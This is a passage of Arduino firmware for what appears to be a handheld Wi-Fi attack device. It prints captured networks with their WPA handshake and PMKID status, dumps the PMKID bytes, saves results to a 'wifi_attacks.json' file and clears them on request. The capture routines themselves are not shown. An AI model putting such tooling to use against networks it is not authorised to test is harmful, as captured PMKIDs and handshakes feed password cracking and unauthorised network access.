    Serial.printf("Total Captured: %d\n", capturedNetworkCount);
    
    for (int i = 0; i < capturedNetworkCount; i++) {
        char ssid[33];
        memcpy(ssid, capturedNetworks[i].ap.ssid, 32);
        ssid[32] = '\0';
        Serial.printf("\n[%d] SSID: %s\n", i + 1, ssid);
        Serial.printf("    Channel: %d\n", capturedNetworks[i].ap.primary);
        Serial.printf("    RSSI: %d dBm\n", capturedNetworks[i].ap.rssi);
        Serial.printf("    Has Handshake: %s\n", capturedNetworks[i].has_handshake ? "Yes" : "No");
        Serial.printf("    Has PMKID: %s\n", capturedNetworks[i].has_pmkid ? "Yes" : "No");
        Serial.printf("    Timestamp: %s\n", capturedNetworks[i].timestamp);
        if (capturedNetworks[i].has_pmkid) {
            Serial.print("    PMKID: ");
            for (int j = 0; j < 16; j++) {
                Serial.printf("%02X", capturedNetworks[i].pmkid_data[j]);
            }
            Serial.println();
        }
    }
    Serial.println("=== End of Results ===\n");
    
    saveCapturedToSPIFFS();
    CenteredStr(40, "✅ Exported to Serial");
    CenteredStr(55, "Check Serial Monitor");
    u8g2.sendBuffer();
    delay(2000);
}

void wifiAttackClearResults() {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    CenteredStr(20, "Clear Results?");
    CenteredStr(35, "SEL: Yes  BACK: No");
    u8g2.sendBuffer();
    
    bool waiting = true;
    while (waiting) {
        if (isButtonPressed(BTN_SELECT)) {
            capturedNetworkCount = 0;
            if (SPIFFS.begin(true) && SPIFFS.exists("/wifi_attacks.json")) {
                SPIFFS.remove("/wifi_attacks.json");
            }
            u8g2.clearBuffer();
            CenteredStr(30, "✅ Results Cleared");
            u8g2.sendBuffer();
            delay(1000);
            waiting = false;
        }
        if (isButtonPressed(BTN_BACK)) {
            waiting = false;
        }
        delay(20);
    }
}